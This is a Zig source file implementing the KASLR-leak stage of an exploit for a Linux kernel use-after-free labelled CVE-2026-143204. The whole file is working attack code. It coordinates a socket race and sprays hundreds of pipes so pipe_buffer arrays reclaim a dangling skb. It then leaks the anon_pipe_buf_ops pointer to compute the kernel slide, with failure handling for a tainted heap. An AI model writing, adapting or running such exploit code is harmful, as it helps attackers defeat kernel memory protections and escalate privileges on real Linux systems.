//! CVE-2026-143204 — KASLR slide through the pipe_buffer reclaim
//! (reference: `full_run_leak_stage`).
//!
//! After the gate the victim's `ooo_last_skb` dangles.  The aux pair
//! (`full_leak_aux_thread`) drives a second socket pair so that the freed
//! skb slot is reclaimed by a pipe_buffer ring; the leaked
//! `pipe_buffer[2].ops` (`anon_pipe_buf_ops`) yields the KASLR slide.
//!
//! Failure semantics mirror the reference:
//!   * before the gate: cancel + join the aux thread, close aux fds, return
//!     `miss` so the caller can try another stage;
//!   * after the gate (morphed): every failure is `fatal` — the heap is
//!     already tainted and the process must quarantine, keeping every
//!     descriptor alive.

const std = @import("std");
const s = @import("xr_sys.zig");
const sys = @import("sys.zig");
const net = @import("xr_net.zig");
const race = @import("xr_race.zig");
const profile = @import("xr_profile.zig");

const LEAK_PIPES = 384;
const PIPE_FILL = 8193;
const LOST_LEN = 80;
const AUX_JOIN_TIMEOUT_MS = 2000;

const AuxArg = struct {
    tx: i32 = -1,
    rx: i32 = -1,
    ready: u32 = 0,
    phase: u32 = 0, // 0 wait, 1 go, 2 abort
    b_done: u32 = 0,
    release: u32 = 0,
    err: ?s.SysError = null,
    cpu: u32 = 0,
};

const AuxFds = struct { tx: i32, rx: i32 };

var g_aux: AuxArg = .{};
var g_aux_thread: ?s.Thread = null;
var g_pipes: [LEAK_PIPES][2]i32 = undefined;
var g_pipes_made: u32 = 0;

fn makeAuxPair(filter: []const net.SockFilter) s.SysError!AuxFds {
    // AF_INET listener on loopback, ephemeral port.
    const lfd = try s.socket(s.AF_INET, s.SOCK_STREAM, 0);
    defer sys.close(lfd);
    var one: u32 = 1;
    _ = s.setsockopt(lfd, s.SOL_SOCKET, s.SO_REUSEADDR, &one, 4) catch {};
    var any = s.SockaddrIn{ .family = s.AF_INET, .port = 0, .addr = 0 };
    try s.bind(lfd, &any, @sizeOf(s.SockaddrIn));
    try s.listen(lfd, 64);
    var alen: u32 = @sizeOf(s.SockaddrIn);
    try s.getsockname(lfd, &any, &alen);

    const tx = try s.socket(s.AF_INET, s.SOCK_STREAM, 0);
    errdefer sys.close(tx);
    try net.setIntOpt(tx, s.IPPROTO_TCP, s.TCP_NODELAY, 1);
    try net.connectUntil(tx, &any, @sizeOf(s.SockaddrIn), sys.nowMs() + 500);
    const rx = try net.acceptUntil(lfd, sys.nowMs() + 500);
    errdefer sys.close(rx);
    _ = net.setIntOpt(tx, s.IPPROTO_TCP, s.TCP_NODELAY, 1) catch {};
    _ = net.setIntOpt(rx, s.IPPROTO_TCP, s.TCP_NODELAY, 1) catch {};
    try net.attachHotFilter(rx, filter);
    return .{ .tx = tx, .rx = rx };
}

fn auxThread(_: usize) callconv(.c) u8 {
    const a = &g_aux;
    _ = s.setAffinity(a.cpu) catch {};
    var lost: [LOST_LEN]u8 = @splat('L');
    var behind: [64]u8 = @splat('B');
    net.sendOnce(a.tx, &lost) catch |err| {
        a.err = err;
        s.store32(&a.ready, 1);
        s.store32(&a.b_done, 1);
        return 0;
    };
    s.store32(&a.ready, 1);
    while (s.load32(&a.phase) == 0) {
        s.futexWaitInfinite(&a.phase, 0);
    }
    if (s.load32(&a.phase) == 2) {
        s.store32(&a.b_done, 1);
        return 0;
    }
    var send_ok = true;
    net.sendOnce(a.tx, &behind) catch |err| {
        send_ok = false;
        a.err = err;
    };
    if (send_ok) {
        var byte: [1]u8 = undefined;
        _ = s.recvfrom(a.rx, &byte, s.MSG_PEEK | s.MSG_DONTWAIT) catch {};
    }
    s.store32(&a.b_done, 1);
    while (s.load32(&a.release) == 0) s.futexWaitInfinite(&a.release, 0);
    return 0;
}

/// Wake the aux thread out of whichever phase it is in and join it, WITHOUT
/// closing its sockets.  Used when a post-gate fatal path returns before the
/// normal release/join: the aux fds are hazardous and must stay open, but the
/// thread must not linger after quarantine (joining also frees its stack).
fn stopAuxThreadKeepFds() void {
    s.store32(&g_aux.phase, 2);
    s.store32(&g_aux.release, 1);
    s.futexWake(&g_aux.phase);
    s.futexWake(&g_aux.release);
    if (g_aux_thread) |t| {
        s.join(t, AUX_JOIN_TIMEOUT_MS) catch {};
        g_aux_thread = null;
    }
}

/// Wake the aux thread out of whichever phase it is in, join it, and close
/// both aux sockets.  Only valid when no dangling state exists yet (gate
/// miss); after the gate the aux pair must stay alive.
fn stopAux() void {
    stopAuxThreadKeepFds();
    if (g_aux.tx >= 0) {
        sys.close(g_aux.tx);
        g_aux.tx = -1;
    }
    if (g_aux.rx >= 0) {
        sys.close(g_aux.rx);
        g_aux.rx = -1;
    }
}

fn waitWord(w: *u32, ms: i64) bool {
    const dl = sys.nowMs() + ms;
    while (s.load32(w) == 0) {
        if (sys.nowMs() >= dl or s.expired()) return false;
        std.atomic.spinLoopHint();
    }
    return true;
}

fn waitQueued(fd: i32, required: i32, timeout_ms: i64) bool {
    const dl = sys.nowMs() + timeout_ms;
    while (true) {
        const have = s.fionread(fd) catch return false;
        if (have >= required) return true;
        if (sys.nowMs() >= dl or s.expired()) return false;
        sys.usleep(1000);
    }
}

fn waitAcked(fd: i32, timeout_ms: i64) bool {
    const dl = sys.nowMs() + timeout_ms;
    while (true) {
        const unacked = race.readUnacked(fd) catch return false;
        if (unacked == 0) return true;
        if (sys.nowMs() >= dl or s.expired()) return false;
        sys.usleep(1000);
    }
}

/// Available pipe pairs given RLIMIT_NOFILE, keeping 64 descriptors for the
/// aux pair, race sockets and tracefs files.
fn pipeBudget() s.SysError!u32 {
    const lim = try s.getRlimit(s.RLIMIT_NOFILE);
    const reserve: u64 = 64;
    if (lim.cur <= reserve) return 0;
    const pairs = (lim.cur - reserve) / 2;
    if (pairs >= LEAK_PIPES) return LEAK_PIPES;
    return @intCast(pairs);
}

fn createPipes(want: u32) !void {
    var made: u32 = 0;
    while (made < want) {
        const p = sys.pipe2(s.O_CLOEXEC) catch |err| {
            g_pipes_made = made;
            return err;
        };
        const sz = s.getPipeSize(p[1]) catch |err| {
            sys.close(p[0]);
            sys.close(p[1]);
            g_pipes_made = made;
            return err;
        };
        if (sz != 65536) {
            sys.close(p[0]);
            sys.close(p[1]);
            g_pipes_made = made;
            return error.InvalidPipeCapacity;
        }
        g_pipes[made] = p;
        made += 1;
        g_pipes_made = made;
    }
}

fn resizePipes(size: u32) !void {
    if (g_pipes_made != LEAK_PIPES) return error.IncompleteSpray;
    var i: u32 = 0;
    while (i < g_pipes_made) : (i += 1) {
        const got = try s.setPipeSize(g_pipes[i][1], size);
        if (got != @as(i32, @intCast(size))) return error.InvalidPipeCapacity;
    }
}

fn fillPipes() !void {
    var data: [PIPE_FILL]u8 = @splat('Q');
    if (g_pipes_made != LEAK_PIPES) return error.IncompleteSpray;
    var i: u32 = 0;
    while (i < g_pipes_made) : (i += 1) {
        try sys.writeAll(g_pipes[i][1], &data);
    }
}

/// Retire the spray rings (shrink to 16 KiB) before closing, matching the
/// reference's `full_retire_failed_leak_pipes` + close sequence.
fn closePipes() void {
    var i: u32 = 0;
    while (i < g_pipes_made) : (i += 1) {
        _ = s.setPipeSize(g_pipes[i][1], 16384) catch {};
    }
    i = 0;
    while (i < g_pipes_made) : (i += 1) {
        sys.close(g_pipes[i][0]);
        sys.close(g_pipes[i][1]);
    }
    g_pipes_made = 0;
}

fn scanCandidate(fd: i32) !u64 {
    var data: [64]u8 = @splat(0);
    const n = try s.recvfrom(fd, &data, s.MSG_PEEK | s.MSG_DONTWAIT);
    if (n < 24) return error.NoData;
    return std.mem.readInt(u64, data[16..24], .little);
}

pub fn validateSlide(candidate: u64) ?u64 {
    if (candidate <= profile.ANON_PIPE_BUF_OPS) return null;
    const slide = candidate - profile.ANON_PIPE_BUF_OPS;
    if (slide >= 0x10000000000) return null;
    if ((slide & 0x1fffff) != 0) return null;
    return slide;
}

/// Run one leak stage.  `slot` is the port slot (0..7); `delay_us` is the
/// per-stage race delay.
pub fn runLeakStage(slot: u32, delay_us: u32, filter: []const net.SockFilter, old_cpu: u32, morph_cpu: u32, v_cpu: u32, q_cpu: u32, slide_out: *u64) s.Outcome {
    const budget = pipeBudget() catch LEAK_PIPES;
    if (budget < LEAK_PIPES) return .miss;
    g_aux = .{ .cpu = q_cpu };
    const aux = makeAuxPair(filter) catch {
        stopAux();
        return .miss;
    };
    g_aux.tx = aux.tx;
    g_aux.rx = aux.rx;
    const aux_th = s.spawn(auxThread, 0) catch {
        stopAux();
        return .miss;
    };
    g_aux_thread = aux_th;
    // Every return path must reap the aux thread.  Pre-gate misses go through
    // stopAux(); post-gate fatals skip the normal join below, so this defer
    // wakes/joins the thread but leaves the hazardous aux fds open.
    defer stopAuxThreadKeepFds();
    if (!waitWord(&g_aux.ready, 2000) or g_aux.err != null) {
        stopAux();
        return .miss;
    }
    const aux_rx_bytes = s.fionread(g_aux.rx) catch -1;
    if (aux_rx_bytes != 0) {
        stopAux();
        return .miss;
    }

    const cfg = race.Config{
        .delay_us = delay_us,
        .lead_ns = 10_000,
        .port_offset = slot * 32,
    };
    const run = race.runDualRace(&cfg, filter, old_cpu, morph_cpu, v_cpu, q_cpu);
    switch (run.outcome) {
        .fatal => return .fatal,
        .miss => {
            stopAux();
            return .miss;
        },
        .ok => {},
    }
    var fds = run.result.fds.?;
    // ---- gate passed: from here any failure is fatal (quarantine) ----

    // Reclaim the dangling skb with pipe_buffer arrays.
    _ = s.setAffinity(q_cpu) catch {};
    var ling = s.Linger{ .onoff = 1, .linger = 0 };
    _ = s.setsockopt(fds.q, s.SOL_SOCKET, s.SO_LINGER, &ling, @sizeOf(s.Linger)) catch {};
    sys.close(fds.q);
    fds.q = -1;
    s.store32(&g_aux.phase, 1);
    s.futexWake(&g_aux.phase);
    s.schedYield();
    if (!waitWord(&g_aux.b_done, 2000) or g_aux.err != null) return .fatal;
    var unspec = s.Sockaddr{ .family = s.AF_UNSPEC, .data = @splat(0) };
    s.connect(fds.victim, &unspec, @sizeOf(s.Sockaddr)) catch return .fatal;

    createPipes(LEAK_PIPES) catch return .fatal;

    // release the aux thread and wait for it to exit before touching the
    // aux sockets (reference joins here, before detach/filter work).
    s.store32(&g_aux.release, 1);
    s.futexWake(&g_aux.release);
    if (g_aux_thread) |t| {
        s.join(t, AUX_JOIN_TIMEOUT_MS) catch {};
        g_aux_thread = null;
    }

    // Detach the hot filter so the retransmitted bytes are visible.
    {
        const zero: u32 = 0;
        _ = s.setsockopt(g_aux.rx, s.SOL_SOCKET, s.SO_DETACH_FILTER, &zero, 4) catch {};
    }
    if (!waitQueued(g_aux.rx, LOST_LEN + 64, 5000)) return .fatal;
    net.setIntOpt(g_aux.rx, s.IPPROTO_IP, s.IP_MINTTL, 200) catch {};
    {
        var tmp: [LOST_LEN]u8 = undefined;
        var got: usize = 0;
        while (got < LOST_LEN) {
            const n = s.recvfrom(g_aux.rx, tmp[got..], s.MSG_DONTWAIT) catch return .fatal;
            if (n == 0) return .fatal;
            got += n;
        }
    }
    if (!waitAcked(g_aux.tx, 2000)) return .fatal;

    resizePipes(131072) catch return .fatal;
    fillPipes() catch return .fatal;
    const candidate = scanCandidate(g_aux.rx) catch {
        closePipes();
        return .miss;
    };
    const slide = validateSlide(candidate) orelse {
        closePipes();
        return .miss;
    };
    closePipes();
    slide_out.* = slide;
    return .ok;
}
